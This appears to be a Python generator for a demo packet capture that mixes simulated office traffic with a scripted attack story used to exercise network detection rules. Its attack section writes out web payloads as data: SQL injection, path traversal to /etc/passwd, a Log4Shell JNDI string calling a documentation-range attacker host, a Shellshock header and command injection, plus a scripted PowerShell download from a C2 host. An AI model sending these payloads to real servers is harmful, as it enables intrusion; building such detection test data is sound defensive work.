"""Generate a demo capture: one hour of normal office traffic with an attack story mixed in.

Network: 10.0.0.0/24. Gateway 10.0.0.1, DNS 10.0.0.2, web server 10.0.0.5 (internet-facing), FTP 10.0.0.10,
intranet 10.0.0.12, telnet box 10.0.0.13, NAS 10.0.0.40, workstations 10.0.0.20-10.0.0.35.
Benign internet hosts use 198.18.0.0/15 (RFC 2544); attackers use RFC 5737 documentation ranges.

Attack story (minutes from start):
  +5   203.0.113.45 ping-sweeps the network                         LN-002
  +8   203.0.113.45 port-scans the web server                       LN-001
  +12  203.0.113.45 attacks the web app: sqlmap, SQLi, traversal,   SID 1000001-1000006, 1000010
       Log4Shell, Shellshock, command injection
  +15  10.0.0.23 downloads update.ps1 with PowerShell               SID 1000030, 1000031
  +16  10.0.0.23 beacons to 198.51.100.200:443 every 60 s           LN-008
  +20  203.0.113.45 brute-forces SSH on the web server              LN-003
  +25  spoofed SYN flood against the web server                     LN-004
  +30  10.0.0.23 tunnels data out through DNS                       LN-005
  +33  10.0.0.42 resolves evil-c2.example and connects to it        LN-007
  +35  10.0.0.66 poisons ARP: claims to be the gateway              LN-006
  +40  cleartext FTP password, HTTP Basic auth, telnet              SID 1000020, 1000021, 1000022
  +45  10.0.0.23 uploads 60 MB to 203.0.113.99                      LN-009
"""
import base64
import random
import struct
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .pcap import Writer

GATEWAY_MAC = '02:00:0a:00:00:01'
ATTACKER, C2, EXFIL_DST, BAD_IP = '203.0.113.45', '198.51.100.200', '203.0.113.99', '192.0.2.66'
WEB, DNS, FTP, INTRANET, TELNET, NAS = '10.0.0.5', '10.0.0.2', '10.0.0.10', '10.0.0.12', '10.0.0.13', '10.0.0.40'
VICTIM, IOC_HOST, ARP_ATTACKER = '10.0.0.23', '10.0.0.42', '10.0.0.66'
WORKSTATIONS = [f'10.0.0.{i}' for i in range(20, 36)]
SITES = ['www.example.com', 'mail.example.net', 'docs.example.org', 'cdn.example.com', 'news.example.net',
         'login.example.com', 'api.example.org', 'updates.example.com', 'video.example.net', 'chat.example.org']
BROWSER = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
SNAPLEN = 512  # bulk payload is cut from the stored capture; IP length fields keep the real sizes


def checksum(data):
    if len(data) % 2:
        data += b'\0'
    s = sum(struct.unpack(f'!{len(data) // 2}H', data))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def ip_bytes(ip):
    return bytes(int(x) for x in ip.split('.'))


def mac_bytes(m):
    return bytes.fromhex(m.replace(':', ''))


def mac_of(ip):
    return f'02:00:{":".join(f"{int(x):02x}" for x in ip.split("."))}' if ip.startswith('10.') else GATEWAY_MAC


def ether(src_mac, dst_mac, etype, payload):
    return mac_bytes(dst_mac) + mac_bytes(src_mac) + struct.pack('!H', etype) + payload


def ipv4(src, dst, proto, payload, ttl=64, ident=0):
    hdr = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(payload), ident, 0x4000, ttl, proto, 0, ip_bytes(src), ip_bytes(dst))
    hdr = hdr[:10] + struct.pack('!H', checksum(hdr)) + hdr[12:]
    frame = ether(mac_of(src), mac_of(dst), 0x0800, hdr + payload)
    return frame


def tcp(src, dst, sport, dport, flags, seq=0, ack=0, payload=b''):
    bits = sum(1 << i for i, c in enumerate('FSRPAU') if c in flags)
    hdr = struct.pack('!HHIIHHHH', sport, dport, seq & 0xFFFFFFFF, ack & 0xFFFFFFFF, (5 << 12) | bits, 64240, 0, 0)
    pseudo = ip_bytes(src) + ip_bytes(dst) + struct.pack('!BBH', 0, 6, len(hdr) + len(payload))
    hdr = hdr[:16] + struct.pack('!H', checksum(pseudo + hdr + payload)) + hdr[18:]
    return ipv4(src, dst, 6, hdr + payload)


def udp(src, dst, sport, dport, payload):
    hdr = struct.pack('!HHHH', sport, dport, 8 + len(payload), 0)
    pseudo = ip_bytes(src) + ip_bytes(dst) + struct.pack('!BBH', 0, 17, len(hdr) + len(payload))
    hdr = hdr[:6] + struct.pack('!H', checksum(pseudo + hdr + payload) or 0xFFFF)
    return ipv4(src, dst, 17, hdr + payload)


def icmp_echo(src, dst, ident, seq):
    body = struct.pack('!BBHHH', 8, 0, 0, ident, seq) + b'lantern-demo-ping' * 2
    body = body[:2] + struct.pack('!H', checksum(body)) + body[4:]
    return ipv4(src, dst, 1, body)


def arp(op, sender_mac, sender_ip, target_mac, target_ip):
    body = struct.pack('!HHBBH6s4s6s4s', 1, 0x0800, 6, 4, op, mac_bytes(sender_mac), ip_bytes(sender_ip),
                       mac_bytes(target_mac), ip_bytes(target_ip))
    dst = 'ff:ff:ff:ff:ff:ff' if op == 1 else target_mac
    return ether(sender_mac, dst, 0x0806, body)


def dns_query(qid, name, qtype=1, response=False):
    q = b''.join(bytes([len(l)]) + l.encode() for l in name.split('.')) + b'\0' + struct.pack('!HH', qtype, 1)
    flags = 0x8180 if response else 0x0100
    msg = struct.pack('!HHHHHH', qid, flags, 1, 1 if response else 0, 0, 0) + q
    if response:
        msg += struct.pack('!HHHIH4s', 0xC00C, 1, 1, 300, 4, bytes([198, 18, qid % 250, qid % 200 + 1]))
    return msg


def client_hello(sni):
    name = sni.encode()
    ext = struct.pack('!HHHBH', 0, len(name) + 5, len(name) + 3, 0, len(name)) + name
    body = struct.pack('!H', 0x0303) + bytes(32) + b'\0' + struct.pack('!H', 4) + b'\x13\x01\x13\x02' + b'\x01\x00' + struct.pack('!H', len(ext)) + ext
    hs = b'\x01' + len(body).to_bytes(3, 'big') + body
    return b'\x16\x03\x01' + struct.pack('!H', len(hs)) + hs


def http_get(host, path, ua=BROWSER, extra=''):
    return f'GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nAccept: */*\r\n{extra}\r\n'.encode()


class Capture:
    def __init__(self, start, seed):
        self.start, self.rnd, self.pkts = start, random.Random(seed), []

    def add(self, sec, frame):
        self.pkts.append((self.start + sec, frame))

    def eport(self):
        return self.rnd.randint(49152, 65535)

    def session(self, sec, c, s, sport, exchanges, cport=None, close=True, rtt=0.03):
        """A full TCP session. exchanges: ('c'|'s', bytes or a size in bytes). Sizes send zero-filled data."""
        r = self.rnd
        cport = cport or self.eport()
        sc, ss = r.getrandbits(32), r.getrandbits(32)
        self.add(sec, tcp(c, s, cport, sport, 'S', sc))
        self.add(sec + rtt / 2, tcp(s, c, sport, cport, 'SA', ss, sc + 1))
        sec += rtt
        self.add(sec, tcp(c, s, cport, sport, 'A', sc + 1, ss + 1))
        sc, ss = sc + 1, ss + 1
        for who, data in exchanges:
            if isinstance(data, int):
                chunks = [min(64000, data - i) for i in range(0, data, 64000)]  # large segments, as seen with offload
            else:
                chunks = [data]
            for chunk in chunks:
                payload = bytes(chunk) if isinstance(chunk, int) else chunk
                sec += 0.002
                if who == 'c':
                    self.add(sec, tcp(c, s, cport, sport, 'PA', sc, ss, payload))
                    sc += len(payload)
                    self.add(sec + rtt / 2, tcp(s, c, sport, cport, 'A', ss, sc))
                else:
                    self.add(sec, tcp(s, c, sport, cport, 'PA', ss, sc, payload))
                    ss += len(payload)
                    self.add(sec + rtt / 2, tcp(c, s, cport, sport, 'A', sc, ss))
            sec += rtt
        if close:
            self.add(sec, tcp(c, s, cport, sport, 'FA', sc, ss))
            self.add(sec + rtt / 2, tcp(s, c, sport, cport, 'FA', ss, sc + 1))
            self.add(sec + rtt, tcp(c, s, cport, sport, 'A', sc + 1, ss + 1))
        return sec

    def dns(self, sec, client, name, qtype=1):
        qid, port = self.rnd.randint(1, 65535), self.eport()
        self.add(sec, udp(client, DNS, port, 53, dns_query(qid, name, qtype)))
        self.add(sec + 0.004, udp(DNS, client, 53, port, dns_query(qid, name, qtype, response=True)))

    def write(self, path):
        self.pkts.sort(key=lambda p: p[0])
        with Writer(path, snaplen=SNAPLEN) as w:
            for ts, frame in self.pkts:
                w.write(ts, frame)
        return len(self.pkts)


def generate(path, attacks=True, seed=7, start=None):
    """Write the demo capture to `path`. Returns the number of packets."""
    start = start or (datetime.now(timezone.utc).replace(microsecond=0) - timedelta(hours=1)).timestamp()
    cap = Capture(start, seed)
    r = cap.rnd
    hour = 3600

    # ---- normal traffic ---------------------------------------------------------------------------------
    for _ in range(500):  # staff browsing HTTPS sites
        t, ws, site = r.uniform(0, hour - 60), r.choice(WORKSTATIONS), r.choice(SITES)
        cap.dns(t, ws, site)
        server = f'198.18.{SITES.index(site)}.{r.randint(1, 20)}'
        cap.session(t + 0.01, ws, server, 443, [('c', client_hello(site)), ('s', r.randint(3000, 60000)),
                                               ('c', r.randint(300, 2000)), ('s', r.randint(2000, 200000))])
    for _ in range(300):  # internet visitors on the company website
        t, visitor = r.uniform(0, hour - 60), f'198.19.{r.randint(0, 255)}.{r.randint(1, 254)}'
        for page in r.sample(['/', '/about', '/products', '/products/42', '/contact', '/static/app.css'], r.randint(1, 3)):
            cap.session(t, visitor, WEB, 80, [('c', http_get('shop.example.com', page)), ('s', r.randint(800, 30000))])
            t += r.uniform(1, 20)
    for _ in range(6):  # admin SSH sessions
        cap.session(r.uniform(0, hour - 300), '10.0.0.20', WEB, 22, [('c', 2000), ('s', 8000), ('c', 1500), ('s', 30000)])
    t = r.uniform(0, 200)
    while t < hour - 60:  # telemetry agent: periodic but jittered, which must not look like a C2 beacon
        cap.session(t, '10.0.0.31', '198.18.9.10', 443, [('c', client_hello('telemetry.example.com')), ('s', 4000), ('c', 1200)])
        t += 300 + r.uniform(-120, 120)
    for m in range(0, hour, 60):  # monitoring pings five servers every minute
        for i, srv in enumerate([DNS, WEB, FTP, INTRANET, NAS]):
            cap.add(m + i * 0.1, icmp_echo('10.0.0.3', srv, 77, m // 60))
    for m in range(0, hour, 120):  # normal ARP for the gateway
        ws = r.choice(WORKSTATIONS)
        cap.add(m, arp(1, mac_of(ws), ws, '00:00:00:00:00:00', '10.0.0.1'))
        cap.add(m + 0.001, arp(2, GATEWAY_MAC, '10.0.0.1', mac_of(ws), ws))
    cap.session(600, '10.0.0.21', NAS, 445, [('c', 80_000_000)])  # nightly backup to the NAS: big, but internal
    for i in range(5):  # a few CDN names with long hashed labels: below the tunneling threshold
        cap.dns(r.uniform(0, hour), r.choice(WORKSTATIONS), f'{r.getrandbits(160):040x}.cdn.example.com')

    if attacks:
        # recon: ping sweep, then a port scan of the web server
        for i in range(1, 31):
            cap.add(300 + i * 0.05, icmp_echo(ATTACKER, f'10.0.0.{i}', 4242, i))
        for i, port in enumerate(r.sample(range(1, 1025), 100)):
            p = cap.eport()
            cap.add(480 + i * 0.01, tcp(ATTACKER, WEB, p, port, 'S', 1000))
            cap.add(480 + i * 0.01 + 0.001, tcp(WEB, ATTACKER, port, p, 'SA' if port in (22, 80) else 'RA', 0, 1001))

        # web application attacks
        attacks_http = [
            ('/products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users--', 'sqlmap/1.8.11#stable (https://sqlmap.org)', ''),
            ("/login.php?user=admin'%20OR%20'1'='1&pass=x", 'sqlmap/1.8.11#stable (https://sqlmap.org)', ''),
            ('/download.php?file=../../../../etc/passwd', BROWSER, ''),
            ('/', BROWSER, 'X-Api-Version: ${jndi:ldap://203.0.113.45:1389/Exploit}\r\n'),
            ('/cgi-bin/status', '() { :; }; /bin/bash -c "id"', ''),
            ('/ping.php?host=127.0.0.1;id', BROWSER, ''),
        ]
        for i, (uri, ua, extra) in enumerate(attacks_http):
            cap.session(720 + i * 15, ATTACKER, WEB, 80, [('c', http_get("shop.example.com", uri, ua, extra)), ('s', 400)])

        # victim downloads a script, then beacons to C2 every 60 s
        cap.dns(899, VICTIM, 'cdn-update.example')
        cap.session(900, VICTIM, C2, 80, [('c', http_get('cdn-update.example', '/update.ps1', 'Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.22621.4391')),
                                          ('s', 6000)])
        for i in range(44):
            cap.session(960 + i * 60 + r.uniform(-0.5, 0.5), VICTIM, C2, 443,
                        [('c', client_hello('cdn-update.example')), ('s', 300), ('c', 200)])

        # SSH brute force
        for i in range(40):
            cap.session(1200 + i * 1.2, ATTACKER, WEB, 22, [('s', 40), ('c', 600), ('s', 80)])

        # spoofed SYN flood
        for i in range(2000):
            cap.add(1500 + i * 0.0025, tcp(f'198.51.100.{r.randint(1, 254)}', WEB, cap.eport(), 80, 'S', r.getrandbits(32)))

        # DNS tunneling: data in base32 labels
        for i in range(25):
            chunk = base64.b32encode(r.randbytes(36)).decode().rstrip('=').lower()
            cap.dns(1800 + i * 2, VICTIM, f'{chunk}.{i}.t.tunnel-data.example', qtype=16)

        # known-bad domain and IP
        cap.dns(1980, IOC_HOST, 'evil-c2.example')
        cap.session(1981, IOC_HOST, BAD_IP, 443, [('c', client_hello('evil-c2.example')), ('s', 3000)])

        # ARP poisoning: 10.0.0.66 claims to be the gateway
        for i in range(5):
            cap.add(2100 + i * 2, arp(2, mac_of(ARP_ATTACKER), '10.0.0.1', 'ff:ff:ff:ff:ff:ff', '10.0.0.255'))

        # cleartext credentials
        cap.session(2400, '10.0.0.27', FTP, 21, [('s', b'220 FTP ready\r\n'), ('c', b'USER backup\r\n'), ('s', b'331 Password required\r\n'),
                                                 ('c', b'PASS Summer2026!\r\n'), ('s', b'230 Logged in\r\n')])
        cap.session(2430, '10.0.0.28', INTRANET, 80, [('c', http_get('intranet.corp.example', '/admin', BROWSER, 'Authorization: Basic YWRtaW46YWRtaW4xMjM=\r\n')),
                                                      ('s', 2000)])
        cap.session(2460, '10.0.0.29', TELNET, 23, [('s', b'\xff\xfd\x18\xff\xfd\x20'), ('c', b'\xff\xfb\x18\xff\xfb\x20'), ('s', b'login: '),
                                                    ('c', b'root\r\n')])

        # exfiltration: 60 MB to an outside host
        cap.session(2700, VICTIM, EXFIL_DST, 443, [('c', client_hello('files.example.net')), ('c', 60_000_000), ('s', 500)])

    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    return cap.write(path)
